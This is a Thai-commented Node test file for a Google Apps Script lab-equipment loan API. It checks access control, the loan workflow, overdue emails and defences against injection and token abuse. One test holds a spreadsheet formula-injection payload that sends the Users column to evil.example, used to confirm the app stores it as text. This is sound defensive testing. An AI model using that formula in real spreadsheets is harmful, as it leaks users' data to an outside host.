// ทดสอบ API ใน apps-script/ ด้วยตัวจำลอง (node tools/test-api.js)
process.env.TZ = 'Asia/Bangkok';
const assert = require('assert');
const { createEnv, testToken } = require('./gas-emulator');

const NOW = Date.parse('2026-12-15T10:00:00+07:00'); // วันอังคาร
const env = createEnv({ now: NOW, quiet: true, owner: 'admin@ubu.ac.th' });
const CID = env.props.CLIENT_ID;
const tok = (email, hd = 'ubu.ac.th', aud = CID, name) => testToken(email, hd, aud, name);
let passed = 0;
const t = (name, fn) => { fn(); passed++; console.log('✓', name); };
const ok = r => { assert.strictEqual(r.ok, true, JSON.stringify(r.error)); return r; };
const fail = (r, re) => { assert.strictEqual(r.ok, false, 'ควรล้มเหลว'); if (re) assert.match(r.error, re); return r; };

env.api.setupSheets();
env.api.loadSampleData();
env.api.setupTriggers();

// ผู้ใช้จริงสำหรับทดสอบ
const U = env.sheets.get('Users');
U.appendRow(['t1@ubu.ac.th', 'อ.ทดสอบ หนึ่ง', 'อาจารย์ประจำวิชา', 'อาจารย์', 'TRUE']);
U.appendRow(['t2@ubu.ac.th', 'อ.ทดสอบ สอง', 'อาจารย์ประจำวิชา', 'อาจารย์', 'TRUE']);
U.appendRow(['ex@ubu.ac.th', 'ผู้บริหาร ทดสอบ', 'ผู้บริหาร', 'หัวหน้าภาค', 'TRUE']);
U.appendRow(['off@ubu.ac.th', 'ถูกระงับ', 'เจ้าหน้าที่แลป', '', 'FALSE']);
const T1 = tok('t1@ubu.ac.th'), T2 = tok('t2@ubu.ac.th'), ST = tok('admin@ubu.ac.th'), EX = tok('ex@ubu.ac.th');

t('setup: ครบทุกชีต และผู้รันเป็นเจ้าหน้าที่แลปคนแรก', () => {
  assert.strictEqual(env.sheets.size, 15);
  assert.strictEqual(env.table('Users')[0].role, 'เจ้าหน้าที่แลป');
  assert.strictEqual(env.table('Assets').length, 36);
  assert.strictEqual(env.triggers.length, 2);
  assert.strictEqual(env.props.MAIL_TEST_TO, 'admin@ubu.ac.th');
});

t('ผู้เยี่ยมชม: เห็นครุภัณฑ์ ไม่เห็นราคา ไม่เห็นชื่อผู้ยืม ไม่เห็นงานซ่อม', () => {
  const d = ok(env.get('snapshot')).data;
  assert.strictEqual(d.me, null);
  assert.strictEqual(d.items.length, 36);
  assert.ok(d.items.every(i => i.price === undefined));
  assert.ok(d.reqs.every(r => r.by === '' && ['อนุมัติแล้ว', 'กำลังยืม'].includes(r.status)));
  assert.strictEqual(d.repairs.length, 0);
  assert.strictEqual(d.items[0].no, '6625-001-0012/57');
  assert.strictEqual(d.cats.length, 8);
});

t('ผู้เยี่ยมชมแก้ข้อมูลไม่ได้', () => {
  fail(env.post({ action: 'approveLoan', id: 'R-0418' }), /เข้าสู่ระบบ/);
  fail(env.post({ action: 'deleteAsset', no: '6625-001-0012/57' }), /เข้าสู่ระบบ/);
});

t('login: ปฏิเสธบัญชีนอก @ubu.ac.th, token ผิด client, token ปลอม', () => {
  fail(env.post({ action: 'snapshot', token: tok('x@gmail.com', '') }), /ubu\.ac\.th/);
  fail(env.post({ action: 'snapshot', token: tok('x@ubu.ac.th', 'other.ac.th') }), /ubu\.ac\.th/);
  fail(env.post({ action: 'snapshot', token: tok('x@ubu.ac.th', 'ubu.ac.th', 'evil-client') }), /ไม่ได้ออกให้/);
  fail(env.post({ action: 'snapshot', token: 'forged' }), /หมดอายุ/);
});

t('บัญชี @ubu.ac.th ที่ไม่อยู่ใน Users หรือถูกระงับ = ดูได้แต่ไม่มีสิทธิ์', () => {
  const d = ok(env.post({ action: 'snapshot', token: tok('new@ubu.ac.th') })).data;
  assert.strictEqual(d.me.role, null);
  fail(env.post({ action: 'createLoan', token: tok('new@ubu.ac.th') }), /ยังไม่ได้รับสิทธิ์/);
  assert.strictEqual(ok(env.post({ action: 'snapshot', token: tok('off@ubu.ac.th') })).data.me.role, null);
});

let LID;
t('อาจารย์ยื่นคำขอ (รวมของในชุด) และเห็นเฉพาะคำขอตัวเองแบบเต็ม', () => {
  fail(env.post({ action: 'createLoan', token: T1, use: '2026-12-20', ret: '2026-12-19', items: ['6625-001-0012/57'] }), /ไม่ก่อนวันที่ใช้/);
  fail(env.post({ action: 'createLoan', token: T1, use: '2026-12-20', ret: '2026-12-21', items: ['6625-010-0001/49'] }), /ยืมไม่ได้/);
  const r = ok(env.post({ action: 'createLoan', token: T1, use: '2026-12-20', ret: '2026-12-21', rett: '15:00',
    course: 'ปฏิบัติการฟิสิกส์ 1', sec: 'กลุ่ม 1', room: 'PHY101', n: 30, items: ['6625-001-0031/61'], kits: ['K-T01'], note: 'ทดสอบ' }));
  const mine = r.data.reqs.find(x => x.by === 'อ.ทดสอบ หนึ่ง');
  LID = mine.id;
  assert.strictEqual(LID, 'R-0419');
  assert.deepStrictEqual(mine.items.sort(), ['6625-001-0031/61', '6685-040-0003/56', '6685-040-0010/64'].sort());
  assert.strictEqual(mine.rett, '15:00');
  assert.ok(r.data.items.every(i => i.price === undefined), 'อาจารย์ไม่เห็นราคา');
  const other = ok(env.post({ action: 'snapshot', token: T2 })).data;
  assert.ok(!other.reqs.some(x => x.id === LID), 'คนอื่นไม่เห็นคำขอที่ยังรออนุมัติ');
});

t('อาจารย์/ผู้บริหารอนุมัติไม่ได้ เฉพาะเจ้าหน้าที่แลป', () => {
  fail(env.post({ action: 'approveLoan', token: T1, id: LID }), /เฉพาะ เจ้าหน้าที่แลป/);
  fail(env.post({ action: 'approveLoan', token: EX, id: LID }), /เฉพาะ เจ้าหน้าที่แลป/);
  fail(env.post({ action: 'saveAsset', token: EX, isNew: true, item: {} }));
});

t('ไม่อนุมัติต้องมีเหตุผล และผู้ยืมเห็นเหตุผล + ได้อีเมล', () => {
  fail(env.post({ action: 'rejectLoan', token: ST, id: 'R-0418', reason: '  ' }), /เหตุผล/);
  ok(env.post({ action: 'rejectLoan', token: ST, id: 'R-0418', reason: 'เซนเซอร์ส่งสอบเทียบ' }));
  const l = env.table('Loans').find(x => x.loan_id === 'R-0418');
  assert.strictEqual(l.status, 'ไม่อนุมัติ');
  assert.strictEqual(l.reject_reason, 'เซนเซอร์ส่งสอบเทียบ');
  const m = env.outbox.pop();
  assert.match(m.subject, /ไม่อนุมัติคำขอยืม R-0418/);
  assert.strictEqual(m.to, 'admin@ubu.ac.th', 'MAIL_TEST_TO เปลี่ยนผู้รับ');
});

t('อนุมัติ → ส่งมอบ → รับคืน (ชำรุด 1) อัปเดตสถานะครุภัณฑ์และเปิดงานซ่อม', () => {
  let d = ok(env.post({ action: 'approveLoan', token: ST, id: LID })).data;
  assert.strictEqual(d.items.find(i => i.no === '6685-040-0003/56').status, 'จองแล้ว');
  fail(env.post({ action: 'approveLoan', token: ST, id: LID }), /อนุมัติไม่ได้/);
  d = ok(env.post({ action: 'handOutLoan', token: ST, id: LID })).data;
  assert.strictEqual(d.items.find(i => i.no === '6685-040-0003/56').status, 'ถูกยืม');
  const rep0 = env.table('Repairs').length;
  const r = ok(env.post({ action: 'receiveLoan', token: ST, id: LID, results: [{ no: '6685-040-0003/56', cond: 'ชำรุด', note: 'ขั้วหลุด' }, { no: '6625-001-0031/61', cond: 'ดี' }] }));
  assert.match(r.msg, /งานซ่อม 1/);
  d = r.data;
  assert.strictEqual(d.items.find(i => i.no === '6685-040-0003/56').status, 'ส่งซ่อม');
  assert.strictEqual(d.items.find(i => i.no === '6685-040-0010/64').status, 'ว่าง');
  assert.strictEqual(env.table('Repairs').length, rep0 + 1);
  const req = d.reqs.find(x => x.id === LID);
  assert.strictEqual(req.status, 'คืนแล้ว');
  assert.strictEqual(req.back, '2026-12-15');
});

t('ทะเบียน: เพิ่ม/แก้/ลบแบบซ่อน/กู้คืน เฉพาะเจ้าหน้าที่แลป', () => {
  const item = { no: '6625-001-0099/68', name: 'มัลติมิเตอร์ใหม่', cat: 0, model: 'X', year: 2568, price: 3000, room: 'PHY201', cab: 'ตู้ A1', box: '—', status: 'ว่าง', cond: 'ดี', lbl: false };
  fail(env.post({ action: 'saveAsset', token: T1, isNew: true, item }), /เจ้าหน้าที่แลป/);
  fail(env.post({ action: 'saveAsset', token: ST, isNew: true, item: Object.assign({}, item, { no: '123' }) }), /รูปแบบ/);
  ok(env.post({ action: 'saveAsset', token: ST, isNew: true, item }));
  fail(env.post({ action: 'saveAsset', token: ST, isNew: true, item }), /มีในระบบแล้ว/);
  const a = env.table('Assets').find(x => x.asset_no === item.no);
  assert.strictEqual(a.qr_content, item.no, 'QR = เลขทะเบียน');
  ok(env.post({ action: 'saveAsset', token: ST, item: Object.assign({}, item, { name: 'แก้ชื่อ' }) }));
  fail(env.post({ action: 'deleteAsset', token: ST, no: '6625-001-0013/57' }), /ลบไม่ได้/);
  let d = ok(env.post({ action: 'deleteAsset', token: ST, no: item.no, reason: 'บันทึกผิด / ซ้ำ' })).data;
  assert.ok(!d.items.some(i => i.no === item.no));
  assert.strictEqual(env.table('Assets').find(x => x.asset_no === item.no).deleted, true);
  d = ok(env.post({ action: 'restoreAsset', token: ST, no: item.no })).data;
  assert.strictEqual(d.items.find(i => i.no === item.no).name, 'แก้ชื่อ');
  ok(env.post({ action: 'markLabeled', token: ST, nos: [item.no] }));
  assert.ok(ok(env.post({ action: 'snapshot', token: ST })).data.items.find(i => i.no === item.no).lbl);
});

t('แจ้งชำรุด (อาจารย์) / เปลี่ยนสถานะซ่อม (เจ้าหน้าที่) / ตรวจนับ', () => {
  let d = ok(env.post({ action: 'reportRepair', token: T2, no: '6625-001-0012/57', issue: 'จอเสีย' })).data;
  assert.strictEqual(d.repairs.length, 1, 'อาจารย์เห็นเฉพาะที่ตัวเองแจ้ง');
  const id = d.repairs[0].id;
  fail(env.post({ action: 'setRepairStatus', token: T2, id, status: 'ซ่อมเสร็จ' }));
  d = ok(env.post({ action: 'setRepairStatus', token: ST, id, status: 'ซ่อมเสร็จ' })).data;
  assert.strictEqual(d.items.find(i => i.no === '6625-001-0012/57').status, 'ว่าง');
  const c0 = d.audit.counted.length;
  d = ok(env.post({ action: 'countAsset', token: ST, no: '6625-020-0040/52' })).data;
  assert.strictEqual(d.audit.counted.length, c0 + 1);
  assert.ok(!d.audit.missing.includes('6625-020-0040/52'), 'ที่เคยไม่พบ เปลี่ยนเป็นพบ');
});

t('อีเมลเกินกำหนด: วันแรก แล้วทุก 3 วัน (สำเนาเจ้าหน้าที่แลป)', () => {
  env.outbox.length = 0;
  // ข้อมูลตัวอย่าง: R-0412 กำหนดคืน -4 วัน, R-0408 -10 วัน (ยังไม่เคยส่ง) → ส่งวันนี้
  assert.strictEqual(env.api.dailyOverdue(), 2);
  assert.match(env.outbox[0].subject, /cc admin@ubu\.ac\.th/);
  assert.strictEqual(env.api.dailyOverdue(), 0, 'วันเดียวกันไม่ส่งซ้ำ');
  assert.ok(!env.outbox.some(m => /R-0415/.test(m.subject)), 'กำหนดคืนวันนี้ ยังไม่ส่ง');
  // พรุ่งนี้: R-0415, R-0416 (กำหนดคืนวันนี้) เลยกำหนดวันแรก → ส่ง 2 ฉบับ, R-0412/R-0408 ยังไม่ครบ 3 วัน
  env.clock.now += 864e5; assert.strictEqual(env.api.dailyOverdue(), 2, 'เลยกำหนดวันแรก');
  env.clock.now += 864e5; assert.strictEqual(env.api.dailyOverdue(), 0);
  env.clock.now += 864e5; assert.strictEqual(env.api.dailyOverdue(), 2, 'ครบ 3 วันเตือนซ้ำ (R-0412, R-0408)');
  env.clock.now = NOW;
  const d = ok(env.post({ action: 'snapshot', token: ST })).data;
  assert.strictEqual(d.reqs.find(r => r.id === 'R-0408').mails.length, 2);
});

t('สรุปรายสัปดาห์ถึงผู้บริหาร: ค้างคืน + คืนล่าช้าสัปดาห์ก่อน', () => {
  env.outbox.length = 0;
  const n = env.api.weeklySummary();
  assert.strictEqual(n, 2);
  const m = env.outbox[0];
  assert.match(m.subject, /ex@ubu\.ac\.th/);
  assert.match(m.htmlBody, /R-0408/);
  assert.match(m.htmlBody, /R-0405/, 'R-0405 คืนช้าในสัปดาห์ก่อน');
});


t('กันสูตรในชีต: ข้อความขึ้นต้นด้วย = + - @ ถูกเก็บเป็นข้อความ', () => {
  const evil = '=IMAGE("https://evil.example/?"&JOIN(",",Users!A:A))';
  const r = ok(env.post({ action: 'createLoan', token: T1, use: '2026-12-22', ret: '2026-12-22', items: ['6625-001-0012/57'],
    note: evil, course: '+1+2', sec: '@x', room: '-3' }));
  const raw = env.sheets.get('Loans')._data.find(x => String(x[0]).includes(r.msg.match(/R-\d+/)[0]));
  assert.ok(raw.includes("'" + evil) && raw.includes("'+1+2") && raw.includes("'@x") && raw.includes("'-3"), 'มี \' นำหน้าในชีต');
  const mine = ok(env.post({ action: 'snapshot', token: T1 })).data.reqs.find(x => x.note === evil);
  assert.ok(mine, 'อ่านกลับมาเป็นข้อความเดิม ไม่มี \' ติดมา');
  ok(env.post({ action: 'rejectLoan', token: ST, id: mine.id, reason: '=1+1' }));
  assert.ok(env.sheets.get('Loans')._data.some(x => x.includes("'=1+1")), 'update_ ก็กันด้วย');
});

t('กันยิงรัว: token ที่ไม่ใช่ JWT ไม่ถาม Google, token เดิมที่ไม่ผ่านไม่ถามซ้ำ', () => {
  const n0 = env.fetches.length;
  fail(env.post({ action: 'snapshot', token: 'x'.repeat(500) }), /หมดอายุ/);
  fail(env.post({ action: 'snapshot', token: 'a.b.c' }), /หมดอายุ/);
  assert.strictEqual(env.fetches.length, n0, 'ไม่เรียก tokeninfo');
  const bad = 'eyJhbGciOiJ0ZXN0In0.' + Buffer.from('nope').toString('base64url') + '.' + 'y'.repeat(90);
  fail(env.post({ action: 'snapshot', token: bad }), /หมดอายุ/);
  fail(env.post({ action: 'snapshot', token: bad }), /หมดอายุ/);
  assert.strictEqual(env.fetches.length, n0 + 1, 'ถาม Google ครั้งเดียว');
});

t('แคช snapshot ของผู้เยี่ยมชม: อ่านจากแคช และล้างทันทีเมื่อมีการบันทึก', () => {
  const a = ok(env.get('snapshot')).data;
  assert.ok(env.cache.gsnap_n, 'มีแคช');
  const no = a.items[1].no;
  const it = ok(env.post({ action: 'snapshot', token: ST })).data.items.find(i => i.no === no);
  ok(env.post({ action: 'saveAsset', token: ST, item: Object.assign({}, it, { name: 'ชื่อใหม่ทดสอบแคช' }) }));
  assert.strictEqual(ok(env.get('snapshot')).data.items.find(i => i.no === no).name, 'ชื่อใหม่ทดสอบแคช');
  assert.strictEqual(ok(env.get('snapshot')).data.me, null);
});

t('AuditLog บันทึกทุกการเขียน', () => {
  const log = env.table('AuditLog');
  assert.ok(log.some(l => l.action === 'rejectLoan' && l.email === 'admin@ubu.ac.th'));
  assert.ok(log.length >= 12);
});

console.log(`\nผ่าน ${passed} ชุดทดสอบ`);
